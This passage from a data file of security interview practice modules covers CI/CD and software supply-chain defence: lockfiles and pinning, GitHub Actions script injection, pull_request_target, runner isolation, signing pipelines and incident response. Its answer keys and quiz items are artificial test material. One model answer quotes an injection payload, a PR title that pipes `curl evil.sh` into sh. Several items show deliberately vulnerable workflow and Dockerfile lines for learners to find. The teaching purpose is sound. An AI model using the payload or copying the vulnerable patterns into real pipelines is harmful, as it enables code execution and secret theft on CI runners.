
    // ───────────────────────── H. Dependencies ─────────────────────────
    {
      id: 'sc-deps',
      title: 'Lockfiles, pinned digests and automated updates',
      level: 'core',
      setup:
        "The interviewer inherited a repo where builds sometimes pull different dependency versions on different days.",
      steps: [
        {
          id: 'sc-deps-1',
          kind: 'open',
          interviewer:
            "Our builds aren't reproducible, since the same commit yields different dependency versions on different days. How do you fix that without freezing the project and falling behind on patches?",
          modelAnswer:
            "Two halves: pin everything, then automate moving the pins. Pinning means committing lockfiles, with integrity hashes, and installing strictly from them, so `npm ci`, `pip install --require-hashes`, or the equivalent. For containers, I reference base images by digest, not tag, because a tag is mutable and can change under me. A comment with the human-readable version keeps it understandable.\n\nPinning alone is dangerous, because pins go stale and you stop receiving security fixes. So I add Renovate or Dependabot to open pull requests that update lockfiles, digests and GitHub Action SHAs. I group minor and patch updates to limit noise, auto-merge only low-risk updates that pass CI, and require review for majors.\n\nA cooldown, for example waiting a few days after a release before proposing it, reduces exposure to freshly published malicious versions, though security fixes should bypass it.\n\nTrade-off: more PRs and more CI cost, in exchange for reproducibility and a clear audit trail for every change. I would measure the median age of dependencies and the time from a fix release to it being deployed.",
          keyPoints: [
            'Lockfiles with hashes and install strictly from them',
            'Pin base images by digest, not mutable tags',
            'Automate updates with Renovate or Dependabot, including digests and action SHAs',
            'Grouping and auto-merge policy to control noise',
            'Cooldown for new releases, with a security-fix exception',
          ],
        },
        {
          id: 'sc-deps-2',
          kind: 'code-bug',
          bridge: "Good. Here's the Dockerfile that started this. Where does reproducibility leak?",
          interviewer:
            'The base image is pinned by digest, yet two builds of this Dockerfile still produce different dependency trees. Click the line.',
          code: {
            lang: 'text',
            source:
              'FROM node:20-alpine@sha256:<digest>\nWORKDIR /app\nCOPY package.json package-lock.json ./\nRUN npm install\nCOPY . .\nUSER node\nCMD ["node", "server.js"]',
          },
          bugLines: [4],
          explanation:
            'npm install can resolve versions and rewrite the lockfile, so the tree may drift from what was committed. npm ci installs exactly what the lockfile specifies and fails if package.json and the lockfile disagree.',
          fixedSource: 'RUN npm ci --omit=dev',
        },
        {
          id: 'sc-deps-3',
          kind: 'mcq',
          bridge: "Yes. Now a question on the pinning itself.",
          interviewer:
            'Why pin a GitHub Action or container base image to a digest or commit SHA rather than a version tag like v4?',
          options: [
            {
              text: 'Tags are slower for the runner to resolve',
              why: 'Resolution speed is not the reason; the concern is security and determinism.',
            },
            {
              text: 'A tag can be moved to point at different content, so a compromised upstream can silently change what you run; a digest or SHA is immutable',
              why: 'Tags are mutable references. The attack on tj-actions style compromises relied on retargeting tags; a content hash cannot be silently changed.',
            },
            {
              text: 'Digests make the image smaller',
              why: 'A digest identifies content and has no effect on image size.',
            },
            {
              text: 'Tags are not supported by Renovate',
              why: 'Renovate supports tags, and also can update digests and SHAs.',
            },
          ],
          answerIndex: 1,
        },
        {
          id: 'sc-deps-4',
          kind: 'open',
          bridge: "Good. Now the policy side of staying patched.",
          interviewer:
            "How would you set patch SLAs across about 80 services, and handle the teams that miss them?",
          modelAnswer:
            "I would define SLAs by risk class, not one number: for example, actively exploited or internet-facing critical within days, other criticals within a couple of weeks, highs within a month or so, and the rest on the normal cadence. The numbers matter less than being written down, agreed with engineering leadership, and measurable.\n\nThen I make meeting them cheap. Automated update PRs with good test coverage mean a patch is a merge, not a project. A shared base image owned by the platform team means one rebuild fixes OS-level findings for dozens of services, as long as services rebuild on a schedule.\n\nFor misses, the policy should be visible, not punitive: a dashboard of SLA breaches per team, an owner for each exception, and an expiry on every exception with a compensating control, such as a WAF rule or network restriction, if the patch is blocked.\n\nI would escalate through the engineering line, not security chasing individuals. The metrics are the percentage of findings fixed within SLA, mean age of open criticals, and the count of expired exceptions. If one team consistently misses, I look for the structural cause, such as no test coverage or an unmaintained service.",
          keyPoints: [
            'SLAs tiered by exploitability and exposure',
            'Makes patching cheap: automated PRs, shared base images',
            'Exceptions with owner, expiry and compensating control',
            'Visibility via dashboards and escalation through engineering management',
            'Looks for structural causes of repeated misses',
          ],
        },
      ],
      takeaway:
        'Pin by content hash, install from lockfiles with npm ci style commands, and automate updates so staying patched is cheap.',
    },

    // ───────────────────────── I. Script injection ─────────────────────────
    {
      id: 'sc-ci-inject',
      title: 'Script injection in GitHub Actions',
      level: 'core',
      setup:
        "The interviewer is reviewing a repo whose workflows interpolate pull request data straight into shell steps.",
      steps: [
        {
          id: 'sc-ci-inject-1',
          kind: 'open',
          interviewer:
            "A workflow runs echo with the pull request title inside a run step. Why is that dangerous even on a public repo with no secrets, and how do you write it safely?",
          modelAnswer:
            "GitHub evaluates the expression syntax before the shell ever runs. The value is textually substituted into the script. So if a pull request title is `a\"; curl evil.sh | sh; \"`, the runner executes that as part of the command. Titles, branch names, issue bodies, and commit messages are all attacker-controlled, which makes this classic injection.\n\nEven without secrets, the attacker gets code execution on the runner, can read the GITHUB_TOKEN available to the job, and can try to poison caches or artifacts that later privileged workflows consume.\n\nThe safe pattern is to pass untrusted values through an intermediate environment variable and reference the variable in the shell with normal quoting. The value then arrives as data in the shell, not as code in the script. For complex logic, use a script file or a JavaScript action that reads from the event payload directly.\n\nAdditionally I would set minimal permissions on the token so a successful injection can do little, and run a linter such as zizmor or actionlint in CI to catch these patterns. I would also grep existing workflows for github.event.* inside run blocks as a first sweep.",
          keyPoints: [
            'Expression is substituted into the script text before execution',
            'Names attacker-controlled fields: titles, branch names, issue bodies',
            'Impact: code execution, token theft, cache or artifact poisoning',
            'Fix: pass through env variable and quote it in shell',
            'Defense in depth: minimal token permissions and workflow linting',
          ],
        },
        {
          id: 'sc-ci-inject-2',
          kind: 'code-bug',
          bridge: "That's the pattern. Here is a workflow in the wild. Find the vulnerable line.",
          interviewer: 'Click the line that allows a pull request author to run arbitrary shell commands.',
          code: {
            lang: 'yaml',
            source:
              'name: greet\non:\n  pull_request:\n    types: [opened, edited]\npermissions:\n  contents: read\njobs:\n  label:\n    runs-on: ubuntu-latest\n    steps:\n      - name: Log title\n        run: echo "Title is \${{ github.event.pull_request.title }}"',
          },
          bugLines: [12],
          explanation:
            'The title expression is expanded into the script text, so a crafted title closes the quote and injects commands. Pass it through env and refer to it as a shell variable.',
          fixedSource:
            '      - name: Log title\n        env:\n          TITLE: \${{ github.event.pull_request.title }}\n        run: echo "Title is $TITLE"',
        },
        {
          id: 'sc-ci-inject-3',
          kind: 'code-fill',
          bridge: 'Right. Write the safe version.',
          interviewer: 'Complete the step so the branch name is passed as data, not interpolated into the script.',
          lang: 'yaml',
          template:
            '- name: Show branch\n  ___:\n    BRANCH: \${{ github.head_ref }}\n  run: echo "Branch is ___"',
          blanks: [['env'], ['$BRANCH', '"$BRANCH"', '${BRANCH}', '$' + '{BRANCH}']],
          explanation:
            'Setting the value under env makes it an environment variable that the shell expands as data. The run script then references $BRANCH, with no GitHub expression inside the script text.',
        },
        {
          id: 'sc-ci-inject-4',
          kind: 'mcq',
          bridge: 'Good. Which of these inputs would you still treat as untrusted?',
          interviewer:
            'Which of these values is NOT attacker-controllable by an outside contributor who opens a pull request from a fork?',
          options: [
            {
              text: 'github.event.pull_request.head.ref',
              why: 'This is the branch name chosen by the fork author, so it is attacker-controlled.',
            },
            {
              text: 'github.event.pull_request.title',
              why: 'The author sets the title freely, so it is attacker-controlled.',
            },
            {
              text: 'github.repository',
              why: 'This is the base repository name, set by the repo owner rather than the contributor, so it is not controllable by the PR author.',
            },
            {
              text: 'github.event.pull_request.body',
              why: 'The description is free text written by the PR author, so it is attacker-controlled input.',
            },
          ],
          answerIndex: 2,
        },
      ],
      takeaway:
        'Never interpolate event data into run scripts. Route it through env variables, minimise token permissions, and lint workflows.',
    },

    // ───────────────────────── J. pull_request_target and permissions ─────────────────────────
    {
      id: 'sc-ci-prt',
      title: 'pull_request_target, token permissions and pinned actions',
      level: 'deep',
      setup:
        "The interviewer maintains an open-source project and is nervous about workflows triggered by outside contributors.",
      steps: [
        {
          id: 'sc-ci-prt-1',
          kind: 'open',
          interviewer:
            "Explain why pull_request_target is considered dangerous, when it is legitimately needed, and how you'd harden GITHUB_TOKEN and third-party actions around it.",
          modelAnswer:
            "A normal pull_request run from a fork gets a read-only token and no secrets, which is the safe default. pull_request_target runs in the context of the base repository, with a token that can have write access and with access to secrets. That is useful, for example for labelling or commenting on fork PRs. The danger is when the workflow also checks out and runs the fork's code, because now untrusted code executes with privileged credentials. This is sometimes called a pwn request.\n\nMy rule is: if the workflow uses pull_request_target, it must not check out or execute the PR head, nor build it. For build and test, I use plain pull_request. If I need privileged follow-up, such as commenting results, I split into two workflows: unprivileged one runs the code and uploads an artifact, and a second workflow_run job with careful treatment of that artifact as untrusted data does the privileged part.\n\nFor tokens, I set `permissions: {}` or contents: read at the top, and grant per job only what is needed. For actions, I pin third-party ones to a full commit SHA, since tags can be moved, as happened in the tj-actions compromise, and let Renovate bump them. I also restrict allowed actions in the org settings.",
          keyPoints: [
            'pull_request_target runs with base repo privileges and secrets',
            'Danger is checking out and executing untrusted PR head code',
            'Use pull_request for builds; split privileged follow-up into a separate workflow',
            'Default to minimal GITHUB_TOKEN permissions and grant per job',
            'Pin third-party actions to full commit SHAs and restrict allowed actions',
          ],
        },
        {
          id: 'sc-ci-prt-2',
          kind: 'code-bug',
          bridge: "That is the right mental model. Spot the issue in this workflow.",
          interviewer:
            'This workflow is meant to run tests for outside contributors. Click the line that makes it exploitable.',
          code: {
            lang: 'yaml',
            source:
              'name: ci\non: pull_request_target\npermissions:\n  contents: write\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@<full-commit-sha>\n        with:\n          ref: \${{ github.event.pull_request.head.sha }}\n      - run: npm ci && npm test\n        env:\n          NPM_TOKEN: \${{ secrets.NPM_TOKEN }}',
          },
          bugLines: [11],
          explanation:
            'Checking out the fork head under pull_request_target and then running npm scripts executes untrusted code with a write token and secrets. The fix is to use the pull_request trigger for tests, with no secrets and a read-only token.',
          fixedSource: 'on: pull_request',
        },
        {
          id: 'sc-ci-prt-3',
          kind: 'mcq',
          bridge: "Good. Let me ask about the least-privilege baseline.",
          interviewer:
            'What is the best default for the permissions of GITHUB_TOKEN in a repository workflow?',
          options: [
            {
              text: 'Leave the repository default, which is often read and write for all scopes',
              why: 'Broad defaults mean any compromised step can push code or modify releases. Defaults should be tightened.',
            },
            {
              text: 'Set a top-level permissions block to read-only or empty, and grant specific write scopes only on the jobs that need them',
              why: 'This is least privilege. Each job states its own needs, limiting the blast radius of any injection or compromised action.',
            },
            {
              text: 'Grant write-all to every job so deploys never fail',
              why: 'This maximises blast radius and is the opposite of least privilege.',
            },
            {
              text: 'Remove the token entirely from all workflows',
              why: 'Many steps legitimately need it, such as checkout and publishing; the goal is scoping, not removal.',
            },
          ],
          answerIndex: 1,
        },
        {
          id: 'sc-ci-prt-4',
          kind: 'open',
          bridge: "Okay, one last judgement call about pinning.",
          interviewer:
            "A teammate says pinning actions to SHAs is unreadable and makes upgrades painful, so we should use major version tags from verified publishers. Convince me one way or the other.",
          modelAnswer:
            "I would pin to SHAs for anything not written by us, and I can address the readability and upgrade pain with tooling. The core issue is that a tag is a mutable pointer controlled by whoever owns the action repository. If their account or a maintainer token is compromised, an attacker can move v4 to a malicious commit and every consumer picks it up on the next run, with access to whatever secrets and token permissions that job had. A verified badge on the publisher does not change that.\n\nOn readability, I keep a trailing comment with the version, and Renovate's pinning preset or Dependabot updates both the SHA and the comment, so humans do not hand-edit hashes. Upgrades become reviewable PRs with a diff of the actual change.\n\nPinning is not perfect. A pinned action can still pull unpinned dependencies at runtime, so for the highest-risk ones I would review the code, vendor it, or write a small internal action. A cooldown on updates reduces the chance of adopting a just-compromised release.\n\nMy recommendation: SHA-pin everything, enforce it with an org policy or linter, and accept the small PR overhead.",
          keyPoints: [
            'Tags are mutable and controlled by the action owner',
            'Compromise of a tag affects all consumers on next run',
            'Tooling resolves readability: version comment plus automated bumps',
            'Notes pinning limits: transitive runtime downloads',
            'Enforces via org policy or linter',
          ],
        },
      ],
      takeaway:
        'Never run untrusted code under pull_request_target, default tokens to read-only, and pin third-party actions to commit SHAs with automated bumps.',
    },

    // ───────────────────────── K. Runners and publish tokens ─────────────────────────
    {
      id: 'sc-runners',
      title: 'Self-hosted runners and publish credentials',
      level: 'deep',
      setup:
        "The interviewer runs a shared pool of self-hosted CI runners on long-lived VMs and publishes packages with a stored token.",
      steps: [
        {
          id: 'sc-runners-1',
          kind: 'open',
          interviewer:
            "Our team runs self-hosted runners on persistent VMs inside the production network to save money. What are the risks, and how would you change the design?",
          modelAnswer:
            "A self-hosted runner executes whatever the workflow says, so it is only as trustworthy as the least trusted code that can trigger it. Persistent VMs make it worse: one malicious job can leave a backdoor, tamper with the toolchain, steal credentials cached on disk, or poison caches that the next job, possibly from a more privileged workflow, will trust. Network placement compounds it, because a runner inside the production network is a pivot point.\n\nI would change three things. First, make runners ephemeral: one job per runner, created fresh and destroyed after, for example with actions-runner-controller on Kubernetes or autoscaled instances. Second, isolate by trust level: separate runner groups for public or fork-triggered workflows and for release workflows, with no shared caches between them, and never attach self-hosted runners to public repositories that accept fork PRs. Third, remove network and credential reach: put runners in their own network segment with egress filtering, use OIDC for cloud access instead of stored credentials, and give the instance profile nothing.\n\nCost is the trade-off, in start-up time and warm pool overhead. I would measure job start latency and consider hosted larger runners for sensitive builds.",
          keyPoints: [
            'Runners execute arbitrary workflow code; persistence enables backdoors and cache poisoning',
            'Ephemeral one-job-per-runner design',
            'Separate runner groups by trust level, no shared caches',
            'Network segmentation with egress filtering and no ambient credentials',
            'Trade-off of cost and startup latency',
          ],
        },
        {
          id: 'sc-runners-2',
          kind: 'mcq',
          bridge: "Good. Now the publishing side.",
          interviewer:
            'You publish to a package registry using a long-lived API token stored as a CI secret. What is the strongest improvement?',
          options: [
            {
              text: 'Rotate the token every year',
              why: 'Rotation limits exposure window slightly, but a stolen token still works until rotated, and one year is long.',
            },
            {
              text: 'Use short-lived credentials from OIDC trusted publishing, tied to a specific repo and workflow, so there is no stored secret to steal',
              why: 'The registry exchanges the workflow identity token for a short-lived upload credential. Nothing durable exists to leak, and the publisher identity is restricted to your repo and workflow.',
            },
            {
              text: 'Store the token base64-encoded',
              why: 'Encoding is not protection; anyone with the value can decode it trivially.',
            },
            {
              text: 'Share the token with fewer people on the team',
              why: 'This reduces human exposure but leaves the CI secret as a durable target.',
            },
          ],
          answerIndex: 1,
        },
        {
          id: 'sc-runners-3',
          kind: 'oneword',
          bridge: 'Yes. Name the identity protocol that makes that possible.',
          interviewer:
            'Which protocol, whose identity tokens GitHub Actions issues to jobs, lets a workflow prove who it is to a cloud or registry without a stored secret?',
          accepted: ['oidc', 'openid connect', 'openid connect oidc', 'open id connect'],
          explanation:
            'OIDC (OpenID Connect) tokens carry claims such as repository, workflow and ref. The relying party validates the token and maps those claims to a role or publisher, issuing a short-lived credential.',
        },
        {
          id: 'sc-runners-4',
          kind: 'open',
          bridge: "Now let's say it already happened.",
          interviewer:
            "You learn that a publish token for one of your internal packages was exposed in a CI log last week, and the package has about 2,000 internal consumers. Walk me through the response.",
          modelAnswer:
            "First, contain: revoke the token immediately, even before I know whether it was used, because revocation is cheap. Then replace it with a new credential, ideally moving that pipeline to OIDC trusted publishing so this class of problem goes away.\n\nSecond, determine impact. I pull the registry audit logs and compare every publish since the exposure window against our CI's release history. Any version published that did not come from a CI run with matching provenance is suspect. I also check download and install logs and look for unexpected new versions or changed integrity hashes.\n\nThird, if a malicious version exists, yank or unpublish it, and publish a clean version with a higher number, since consumers on lockfiles will keep the bad version until they update. I use SBOM and lockfile data to identify which of the 2,000 consumers installed it, and notify them with specific remediation, such as rebuilding without the cache and rotating any secrets those builds could access.\n\nFinally, fix root causes: scrub the log and fix the leak path, add secret scanning and masking, and add a verification step so consumers check provenance on internal packages. I would write it up as a blameless postmortem.",
          keyPoints: [
            'Revoke immediately and replace, ideally with OIDC trusted publishing',
            'Audit registry logs against known CI releases',
            'Yank malicious versions and publish a clean higher version',
            'Use SBOMs and lockfiles to find affected consumers',
            'Fix root cause and add detection',
          ],
        },
      ],
      takeaway:
        'Make runners ephemeral and isolated by trust level, replace stored publish tokens with OIDC, and keep audit trails to scope any incident.',
    },

    // ───────────────────────── L. End-to-end pipeline ─────────────────────────
    {
      id: 'sc-pipeline',
      title: 'Putting it together: build, sign, attest, enforce',
      level: 'deep',
      setup:
        "The interviewer asks you to describe the capstone you would build in a lab: an end-to-end secure pipeline that you can demo.",
      steps: [
        {
          id: 'sc-pipeline-1',
          kind: 'open',
          interviewer:
            "Design an end-to-end pipeline for one service: from commit to a cluster that refuses anything unsigned. Which steps, in what order, and what do you fail on?",
          modelAnswer:
            "On a push to main, the workflow builds the image and pushes it, capturing the digest from the build step. All later steps operate on that digest, never a tag.\n\nNext I generate an SBOM from the pushed image with Syft, then scan with Trivy and fail the job on fixable HIGH or CRITICAL findings. Order matters here: I scan and gate before signing, because a signature should mean the image passed our checks.\n\nThen, with `id-token: write`, I sign the digest keylessly with Cosign and attach a provenance attestation, plus the SBOM as an attestation. The signing identity is the workflow on the protected branch.\n\nOn the cluster, Kyverno runs a verifyImages policy requiring a signature from that exact workflow identity and issuer for our registry paths. I start in Audit, then flip to Enforce, and restrict images to our registry.\n\nTo prove it, I deploy an unsigned image and capture the admission denial message, then deploy the signed one and show it running.\n\nWhat I would watch: pipeline duration added by scanning, the denial rate, and that third-party images are mirrored and re-signed or explicitly exempted. Known gap: a malicious but reviewed commit still gets a valid signature.",
          keyPoints: [
            'Operates on the image digest throughout',
            'SBOM then scan gate before signing so signature implies checks passed',
            'Keyless signing with OIDC; provenance and SBOM attestations',
            'Kyverno verifyImages pinned to workflow identity and issuer',
            'Demonstrates denial of an unsigned image and states residual risk',
          ],
          code: {
            lang: 'yaml',
            caption: 'Core of the release job, after the image is built and pushed.',
            source:
              '- run: syft ghcr.io/acme/app@\${{ steps.build.outputs.digest }} -o cyclonedx-json=sbom.cdx.json\n- run: trivy image --severity HIGH,CRITICAL --exit-code 1 --ignore-unfixed ghcr.io/acme/app@\${{ steps.build.outputs.digest }}\n- run: cosign sign --yes ghcr.io/acme/app@\${{ steps.build.outputs.digest }}\n- run: cosign attest --yes --type cyclonedx --predicate sbom.cdx.json ghcr.io/acme/app@\${{ steps.build.outputs.digest }}',
          },
        },
        {
          id: 'sc-pipeline-2',
          kind: 'code-fill',
          bridge: "Nice ordering. Let me check the attestation step.",
          interviewer:
            'Fill in the cosign command that attaches the SBOM as a signed attestation of CycloneDX type.',
          lang: 'bash',
          template:
            'cosign ___ --yes --type ___ --predicate sbom.cdx.json ghcr.io/acme/app@sha256:<digest>',
          blanks: [['attest'], ['cyclonedx']],
          explanation:
            'cosign attest signs a predicate and attaches it as an in-toto attestation to the image digest. The --type flag names the predicate type, and cyclonedx is one of the built-in shortcuts alongside spdx, spdxjson and slsaprovenance.',
        },
        {
          id: 'sc-pipeline-3',
          kind: 'mcq',
          bridge: "Good. Now consider failure modes of your demo.",
          interviewer:
            'You deploy an unsigned image and it is still admitted, even though the Kyverno policy is in Enforce mode and matches your registry. Which cause should you check FIRST?',
          options: [
            {
              text: 'Whether the Sigstore public Rekor log is down',
              why: 'An outage would cause verification failures and denials, not silent admission of unsigned images.',
            },
            {
              text: 'Whether the policy excludes the namespace, or whether the webhook is not actually registered or is configured to fail open',
              why: 'Silent admission usually means the webhook never saw or could not enforce the request: namespace exclusions, a missing webhook configuration, or a fail-open failure policy while the webhook is unreachable.',
            },
            {
              text: 'Whether the image has too many layers',
              why: 'Layer count has no bearing on admission policy.',
            },
            {
              text: 'Whether the SBOM format is SPDX instead of CycloneDX',
              why: 'SBOM format is irrelevant to a signature verification rule.',
            },
          ],
          answerIndex: 1,
        },
        {
          id: 'sc-pipeline-4',
          kind: 'open',
          bridge: "Right. Last question: how do you convince a team to adopt this?",
          interviewer:
            "You've shown the demo. A product team asks, 'what does this cost us, and what do we get?' How do you answer, and how do you roll it out across 50 services?",
          modelAnswer:
            "I would be concrete about cost: a few minutes of added pipeline time for SBOM, scan and signing, a small amount of YAML that lives in a shared reusable workflow rather than in each repo, and occasional build failures from fixable high-severity findings. What they get: strong assurance that only images built by our pipeline reach production, as long as enforcement has no unreviewed exceptions, fast answers to the next big CVE, and a documented path for customer security questionnaires.\n\nFor rollout, I would not ask 50 teams to copy YAML. I would publish a reusable workflow that does build, scan, sign and attest, and move services onto it with a PR from the platform team. Because the workflow is shared, improvements like a new scanner version roll out centrally.\n\nOn the enforcement side, I would start in audit mode cluster-wide and publish a weekly report of services that would be blocked, which gives teams a deadline and a worklist. Then enforce for the production namespaces first.\n\nI would track adoption as the percentage of workloads with verified provenance, the number of exceptions and their age, and pipeline duration, so I can show we are not slowing teams down. If duration climbs, I cache the vulnerability database.",
          keyPoints: [
            'Quantifies cost honestly: pipeline time and occasional failures',
            'States concrete benefits: provenance guarantee, CVE response, questionnaires',
            'Centralises logic in a reusable workflow',
            'Audit-first rollout with reports, then enforce',
            'Tracks adoption, exceptions and pipeline duration',
          ],
        },
      ],
      takeaway:
        'Scan before you sign, operate on digests, verify exact signer identity at admission, and roll out through a shared reusable workflow with audit-first enforcement.',
    },
    // ───────────────────────── M. Package manager attacks ─────────────────────────
    {
      id: 'sc-pkg-attacks',
      title: 'Install scripts, dependency confusion and stolen maintainer tokens',
      level: 'core',
      setup:
        "The interviewer's company consumes thousands of npm and PyPI packages and also publishes a few internal ones under names that are not registered publicly.",
      steps: [
        {
          id: 'sc-pkg-attacks-1',
          kind: 'open',
          interviewer:
            "Walk me through how a malicious package actually executes on a developer laptop or CI runner, and what you'd change so a bad install is survivable.",
          modelAnswer:
            "The usual execution path is the install itself. npm runs preinstall, install and postinstall lifecycle scripts, and Python source distributions run arbitrary setup code at build time. So the attacker does not need you to import anything; installing is enough. The payload typically reads environment variables, ~/.npmrc, cloud credentials and SSH keys, and exfiltrates them. Recent npm worms used stolen publish tokens to push malicious versions of the victim's own packages, which is how they spread.\n\nThere are two entry routes. Typosquats and compromised maintainers I covered. The other is **dependency confusion**: you have an internal package named acme-billing, the build also consults a public index, and the resolver prefers the higher version number, so an attacker publishes acme-billing 99.0.0 publicly.\n\nWhat I change: install in CI with `--ignore-scripts` where the project allows it and run the few scripts that are genuinely needed explicitly; resolve through one internal proxy registry that serves internal names only from internal sources and uses scopes for npm; give installs no secrets and a network egress allowlist; and use a short cooldown on brand-new releases, since malicious versions are usually pulled within hours or days. Check your package manager version for built-in release-age settings.",
          keyPoints: [
            'Install-time execution via lifecycle scripts and build code',
            'Payload targets environment secrets and tokens on the machine',
            'Dependency confusion: higher public version wins when indexes are mixed',
            'Controls: ignore-scripts, single proxy registry with scopes, no secrets at install',
            'Cooldown on new releases as cheap insurance',
          ],
        },
        {
          id: 'sc-pkg-attacks-2',
          kind: 'code-bug',
          bridge: "You named dependency confusion, so find it in this Dockerfile.",
          interviewer:
            'The team publishes acme-billing to an internal index. Click the line that lets an attacker win with a higher public version.',
          code: {
            lang: 'text',
            source:
              'FROM python:3.12-slim@sha256:<digest>\nCOPY requirements.txt .\nRUN pip install --extra-index-url https://pypi.internal.acme.dev/simple -r requirements.txt\nCOPY . .',
          },
          bugLines: [3],
          explanation:
            'With --extra-index-url pip considers both PyPI and the internal index and picks the best matching version across them, so a public acme-billing 99.0.0 wins. Point --index-url at one internal proxy that mirrors PyPI and serves internal names only from internal storage, and add --require-hashes with a hashed lockfile.',
          fixedSource:
            'RUN pip install --index-url https://pypi.internal.acme.dev/simple --require-hashes -r requirements.txt',
        },
        {
          id: 'sc-pkg-attacks-3',
          kind: 'code-fill',
          bridge: "Good. Now the npm side of containing install-time code.",
          interviewer:
            'Complete the command so CI installs exactly from the lockfile and does not run dependency lifecycle scripts.',
          lang: 'bash',
          template: 'npm ci --___',
          blanks: [['ignore-scripts']],
          explanation:
            'npm ci installs strictly from the lockfile, and --ignore-scripts skips lifecycle scripts of dependencies. Packages that need a build step, such as native modules, must then be rebuilt explicitly, for example with npm rebuild for the specific package.',
        },
      ],
      takeaway:
        'Installing is execution. Use one proxy registry, scopes for internal names, hashed lockfiles, no secrets at install time, and treat scripts as opt-in.',
    },

    // ───────────────────────── N. Compromised action incident ─────────────────────────
    {
      id: 'sc-action-incident',
      title: 'Responding to a compromised third-party action',
      level: 'deep',
      setup:
        "A popular third-party GitHub Action your org uses was just reported compromised: its tags were repointed to code that prints runner secrets into the workflow logs, as happened with tj-actions/changed-files in 2025.",
      steps: [
        {
          id: 'sc-action-incident-1',
          kind: 'open',
          interviewer:
            "It's 3am, the advisory is public and about 300 repos in our org might use that action. What do you do in the first hours, in order?",
          modelAnswer:
            "First, find exposure, not fix it. I search the org for workflows referencing the action, with code search or by cloning and grepping, and then list which runs executed in the compromise window. That tells me which repos actually ran the bad code and which secrets those jobs could see, including ones passed via env and the GITHUB_TOKEN.\n\nSecond, stop the bleeding. Disable or block the action through the org's allowed-actions setting, which is faster than 300 pull requests. Then pin the replacement to a full commit SHA that predates the compromise, or remove the dependency.\n\nThird, assume any secret available to an affected run is burned. I rotate those, starting with cloud and publish credentials, and I look at the logs of those runs for printed secrets. In the 2025 incident they were written to logs in an encoded form, and public repo logs are readable by anyone, so I also treat those as disclosed. For cloud access that used OIDC, I check the audit trail for use of the role from unexpected places.\n\nLast, afterwards: SHA pinning enforced by linter or org policy, and tighter default token permissions. I would track time to a complete exposure list, since that is the number that was slow.",
          keyPoints: [
            'Scopes exposure by workflow search and run history in the compromise window',
            'Blocks the action org-wide before fixing individual repos',
            'Rotates every secret reachable by affected runs, publish and cloud first',
            'Checks logs and cloud audit trails for misuse; public logs count as disclosed',
            'Follow-up: SHA pinning, minimal token permissions',
          ],
        },
        {
          id: 'sc-action-incident-2',
          kind: 'mcq',
          bridge: "Reasonable. One of your teams says they are safe because they pin to v4.",
          interviewer:
            'A team references the action as @v4 and says the pin protects them. Why is that wrong, and what would have protected them?',
          options: [
            {
              text: 'v4 is a branch, so it always points at the newest code; SHA pinning is unrelated',
              why: 'Version tags are usually tags, and the problem is that tags are mutable, not that they are branches.',
            },
            {
              text: 'The tag was repointed to the malicious commit, so their next run executed it; a full commit SHA reference would have stayed on the old content',
              why: 'A tag is just a movable pointer. A full SHA names immutable content, so repointing tags does not change what a pinned workflow runs, provided the SHA itself predates the compromise.',
            },
            {
              text: 'Pinning protects only private repositories',
              why: 'Pinning works the same for public and private repositories.',
            },
            {
              text: 'They are safe, because GitHub scans tags for malware before each run',
              why: 'There is no such pre-run scan of third-party actions; trust comes from the reference you choose.',
            },
          ],
          answerIndex: 1,
        },
        {
          id: 'sc-action-incident-3',
          kind: 'mcq',
          bridge: "Right. Last point: which exposure do you rotate first?",
          interviewer:
            'The affected job had a short-lived GITHUB_TOKEN, an npm publish token stored as a secret, and an OIDC role for deploying to production. Which do you deal with first?',
          options: [
            {
              text: 'The GITHUB_TOKEN, because it is the most powerful',
              why: 'It expires when the job ends, so it matters only if the attacker used it during the run. Check, but it is not the first thing to rotate.',
            },
            {
              text: 'The npm publish token and a review of the production role trust and audit logs; they outlive the run or grant production reach',
              why: 'A durable publish token can be used at any time by whoever saw it. The OIDC role gives no stored secret, but you should confirm its trust policy is pinned to the repository and ref and look for unexpected role assumptions.',
            },
            {
              text: 'Nothing, since the logs were deleted',
              why: 'Deleting logs afterwards does not undo disclosure; the data may already have been copied.',
            },
            {
              text: 'Only secrets that appear in the advisory',
              why: 'Advisories list indicators, not your exposure. You rotate by what the job could access.',
            },
          ],
          answerIndex: 1,
        },
      ],
      takeaway:
        'Scope by what each affected run could access, block the action centrally, rotate durable secrets first, and pin actions by SHA so tag repointing cannot reach you.',
    },
  ],
}
